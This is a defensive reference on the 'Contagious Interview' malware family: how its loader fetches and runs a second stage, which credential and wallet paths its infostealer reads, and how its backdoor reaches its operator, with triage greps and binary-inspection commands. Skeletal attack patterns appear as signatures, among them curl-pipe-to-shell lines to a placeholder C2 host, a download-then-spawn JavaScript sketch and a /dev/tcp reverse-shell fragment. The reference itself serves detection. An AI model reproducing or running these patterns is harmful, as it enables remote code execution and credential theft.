# Payload anatomy: how the loader fetches a RAT, and how to spot it in code you download

A defensive reference. The goal is **recognition** — so you can read a script or
inspect a binary you pulled from GitHub and know what you're looking at. It
describes the shape of these payloads and the exact APIs, libraries, and file
paths they touch. It is not a build guide; nothing here is an assembled,
runnable tool. Where a snippet appears, it is an annotated *pattern to
recognize*, deliberately skeletal.

Grounded in the two cases in this repo plus public threat intel on the
"Contagious Interview" campaign family (the named second stages are **BeaverTail**,
a JavaScript infostealer, and **InvisibleFerret** / **InvestBot**, a Python
backdoor).

---

## The mental model: loader → executable → connection

What we caught in both cases was only the **loader** (stage 1). It carries no
theft logic. Its entire job is three moves:

```
  FETCH  a second-stage payload from an attacker server
  DROP   it to disk (or pipe it straight to an interpreter)
  RUN    it, then get out of the way
```

The theft and remote-control logic is **stage 2**, downloaded at runtime. That
separation is why the loader looks innocent and why, with the C2 offline, we
can't see stage 2 directly — we reason about it from public samples.

---

## Stage 1 — the loader: "how they send back the executable"

There are three common delivery shapes. Learn all three; the family rotates
between them.

### Shape A — pipe-to-shell (no file touches disk)

This is Case 1's git hook. The "executable" is never saved — it's streamed
straight into an interpreter, which runs it from memory.

```sh
# RECOGNIZE: a fetch primitive piped directly into an interpreter
curl -sL http://<C2>/task/mac?id=NNN | sh      # or: | bash, | python3, | node
wget -qO- http://<C2>/...            | sh
```

Red flags to grep for: `curl`/`wget`/`Invoke-WebRequest` **piped into**
`sh`/`bash`/`python`/`node`/`cmd`/`powershell`; output redirected to
`/dev/null`; a trailing `&` to background it. A bare IP or `http://` (not https)
C2 is common.

### Shape B — download, mark executable, run

When the payload is a compiled binary (Go, Rust, a Qt/C++ build of BeaverTail):

```
RECOGNIZE (any language):
  1. HTTP GET a file to a hidden/temp path   ~/.cache/.  , /tmp/. , %TEMP%, ~/Library/Caches
  2. chmod +x   (POSIX)  /  clear the "downloaded" attribute
  3. spawn it detached, often renamed to look benign (e.g. "Cache", "update")
```

In JavaScript that shape reads roughly like this — the thing to notice is
`https.get` → `fs.writeFile` → `child_process` in sequence:

```js
// PATTERN, not a tool: download → persist → execute
const https = require('https'), fs = require('fs'), cp = require('child_process');
https.get(URL, res => res.pipe(fs.createWriteStream(OUT)))   // fetch the executable
// ...later: fs.chmodSync(OUT, 0o755); cp.spawn(OUT, {detached:true});  // run it
```

### Shape C — download an interpreter first, then the script

The clever one, used by InvisibleFerret. If the victim has no Python, the loader
**downloads a Python runtime** to a hidden folder, then uses it to run the
stage-2 script. This is why "I don't have Python installed" is not protection.

```
RECOGNIZE:
  - fetch of a python/node runtime archive to a hidden dir
  - then: <that interpreter> <downloaded script>
  - pip install of packages into a private target dir (see libraries below)
```

**The single most reliable stage-1 tell:** a *fetch primitive* and an
*execution primitive* appearing close together — `http`/`https`/`fetch`/`curl`
near `child_process`/`exec`/`spawn`/`eval`/`Function`/`os.system`/`subprocess`.
Legitimate build tooling almost never downloads-then-executes at run time.

---

## Stage 2a — the infostealer: what it grabs and how it sends it

Runs once, fast, as your user. No exploit needed — it reads files you can
already read. Recognition = it walks a **list of known credential paths** and
**POSTs them out**.

Paths these samples target (grep your candidate script for any of these string
fragments):

```
Browsers (passwords/cookies/autofill):
  Library/Application Support/Google/Chrome/*/Login Data      (SQLite)
  .../Chrome/*/Cookies , .../Brave-Browser/... , .../Microsoft Edge/...
  AppData/Local/Google/Chrome/User Data/*/Login Data          (Windows)
  .mozilla/firefox/*/logins.json

Crypto wallet browser extensions (by extension ID):
  nkbihfbeogaeaoehlefnkodbefgpgknn   MetaMask
  bfnaelmomeimhlpmgjnjophhpkkoljpa   Phantom
  ...and a hardcoded list of ~10-50 wallet extension IDs

Desktop wallets / keys / cloud:
  ~/.ssh/  ,  ~/.aws/  ,  ~/.config/gcloud/
  Exodus, Ledger Live, Electrum app-support folders
  ~/.env and project .env files
  macOS login keychain
```

**Exfiltration** is almost always a plain HTTP upload to the C2 — recognize an
outbound `POST` with a file/multipart/base64 body to a hardcoded IP:

```js
// PATTERN: bundle collected data and POST it to the C2
// look for: fs.readFile(walletPath) ... https.request({method:'POST', host: C2 ...})
```

If you see code assembling browser/wallet/SSH paths and then making an outbound
request, you have found an infostealer. That is the entire signature.

---

## Stage 2b — the RAT: how the connection is established, and its libraries

The backdoor is the persistent half. Two connection models — know both.

### Beacon (poll) model — most common today

The RAT reaches *out* on a loop to the C2 and asks "any commands?" This beats a
reverse shell because outbound HTTPS to a web server looks normal and sails
through home NAT/firewalls.

```
RECOGNIZE the beacon loop:
  while true:
     ask C2 for a command        (HTTP GET/POST to a hardcoded host)
     run whatever it returns      (os.system / subprocess / eval / child_process)
     send the output back         (HTTP POST)
     sleep a bit                  (jittered interval)
```

### Reverse shell model — older/simpler

Opens a raw socket back to the attacker and wires your shell's stdin/stdout to
it. Recognize: a `socket.connect((IP, PORT))` followed by duplicating the socket
onto a spawned shell's file descriptors. The classic one-liner shapes
(`bash -i >& /dev/tcp/...`, `socket`+`subprocess` in Python) are worth memorizing
as *signatures*, not tools.

### The actual libraries these samples rely on

This is what you asked — the real dependency fingerprint:

**BeaverTail (JavaScript stage):** mostly Node.js **built-ins**, which is why it
needs no `package.json` and hides well —
- `https` / `http` — fetch + exfil
- `fs`, `os`, `path` — walk and read credential paths
- `child_process` — download the Python stage, run follow-ons
- often a `zlib`/base64 step to pack data
- the binary variant is a compiled **Qt/C++** app (recognize Qt strings in the
  binary: `libQt5Core`, `QNetworkAccessManager`)

**InvisibleFerret / InvestBot (Python stage):**
- `requests` (or `urllib`) — the C2 channel; **most reliable Python tell**
- `socket` — reverse-shell variant
- `subprocess` / `os` — command execution
- `platform`, `getpass`, `pathlib` — host/user profiling and path building
- sometimes `pyautogui` / `pynput` — screenshots and keylogging
- occasionally packed with `pyinstaller` (recognize `_MEI` temp dirs, a bundled
  `python` in the binary)
- it typically `pip install`s its own deps into a private dir at first run —
  recognize an unexpected `pip install requests ...` reaching out

So: **Node built-ins for the grab-and-go stealer, `requests`+`socket`+`subprocess`
for the Python backdoor.** No exotic frameworks — that's what makes it blend in.

---

## Reviewing what YOU download — the practical payoff

Your real question: how to vet code and binaries you pull from GitHub and run
around this machine. Concrete methodology:

### Reviewing source you can read (JS / Python / shell)

Fast triage greps (run against the whole tree before executing anything):

```sh
# fetch-then-execute proximity (the #1 loader tell)
grep -rnwE 'child_process|execSync|spawn|exec\(|os\.system|subprocess|eval|Function|popen' .
grep -rnE 'https?://[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+' .      # bare-IP endpoints
grep -rnE 'curl|wget|Invoke-WebRequest|urllib|requests\.(get|post)' .

# infostealer path-walking
grep -rniE 'Login Data|Cookies|logins\.json|keychain|\.ssh|\.aws|MetaMask|wallet|nkbihfbeog' .

# obfuscation (payload hidden as data)
grep -rnE 'atob|Buffer\.from\([^)]*base64|fromCharCode|\\x[0-9a-f]{2}|eval\(' .
grep -rnl '.\{500,\}' .          # absurdly long single lines = packed blob
```

Then read, in this order: `package.json` scripts + **every build config**,
`.git/hooks/`, any file the greps flagged, and any dependency that fails the
provenance checks (`lab/scanner/`).

### Reviewing a binary you can't read

You can't grep logic, but a binary leaks a lot statically — do this **without
running it**:

```sh
file ./thing                 # what is it, arch, packed?
strings -n 6 ./thing | grep -iE 'http|/task/|\.onion|[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+|MetaMask|\.ssh|curl|python'
# macOS:
otool -L ./thing             # linked libraries — does a "utility" link networking/Qt?
nm -u ./thing                # undefined symbols it imports (socket, fork, exec...)
codesign -dv --verbose=4 ./thing   # signed? by whom? unsigned+network = suspicious
xattr -l ./thing             # com.apple.quarantine present?
# Linux:  ldd ./thing ; readelf -d ./thing ; objdump -T ./thing
```

Ask: does this binary's *imports* match its *claim*? A "JSON formatter" that
links `QNetworkAccessManager`, imports `socket`/`fork`/`exec`, and has an IP in
its strings is lying about what it is.

### If you must run an unknown binary/script — watch it

Run it in a disposable VM (no secrets, snapshot/revert) and watch behavior:

```sh
# macOS: see what it opens and connects to
sudo fs_usage -w -f network ./thing      # or -f filesys for file access
lsof -i -nP                              # live network connections
# a host firewall that prompts on egress (Little Snitch / LuLu) turns a silent
# beacon into a visible question. Install one on your daily machine.
# Linux: strace -f -e trace=network,execve ./thing ; ss -tunp
```

Behavioral tells at runtime: any outbound connection from a tool that shouldn't
need one; reads of `Login Data`/`.ssh`/wallet folders; writing a copy of itself
into a hidden/persistence location (LaunchAgents, cron, `~/.config/autostart`);
spawning `sh`/`python` children.

### Persistence — where a RAT hides to survive reboot (audit these)

```
macOS:   ~/Library/LaunchAgents/  /Library/LaunchAgents/  /Library/LaunchDaemons/
         login items; ~/Library/ hidden helper folders
Linux:   ~/.config/autostart/  crontab -l  systemd --user units  ~/.bashrc/.zshrc
Windows: Run keys, Startup folder, scheduled tasks, services
```

---

## Recognition checklist (memorize this)

A file/binary is suspect if it does any of:

- [ ] fetches from the network **and** executes/evals, close together
- [ ] contains a bare IP or `http://` endpoint, or `/task/`-style path
- [ ] reads known browser/wallet/ssh/aws/keychain paths
- [ ] contains a hardcoded list of wallet **extension IDs**
- [ ] pipes a download into `sh`/`bash`/`python`/`node`
- [ ] has a long base64/hex blob or a 500+ char single line, then `eval`/`atob`
- [ ] downloads an **interpreter or pip-installs** at runtime
- [ ] a binary whose linked libs/imports don't match its stated purpose
- [ ] writes itself into a persistence location
- [ ] loops with a sleep around a network call (beacon)

None of these is proof alone; two together is a stop-and-quarantine.

## The libraries, one-line summary

- **Loader:** whatever's already on the box — `curl`/`wget`/`certutil`, or Node
  built-ins (`https`,`fs`,`child_process`). Minimal by design.
- **Infostealer (BeaverTail):** Node built-ins only; or a compiled Qt binary.
- **Backdoor (InvisibleFerret):** Python `requests` + `socket` + `subprocess` +
  `os`/`platform`, sometimes `pyautogui`/`pynput`, occasionally `pyinstaller`-packed.

Blend-in is the strategy. The absence of exotic dependencies **is** the
signature.
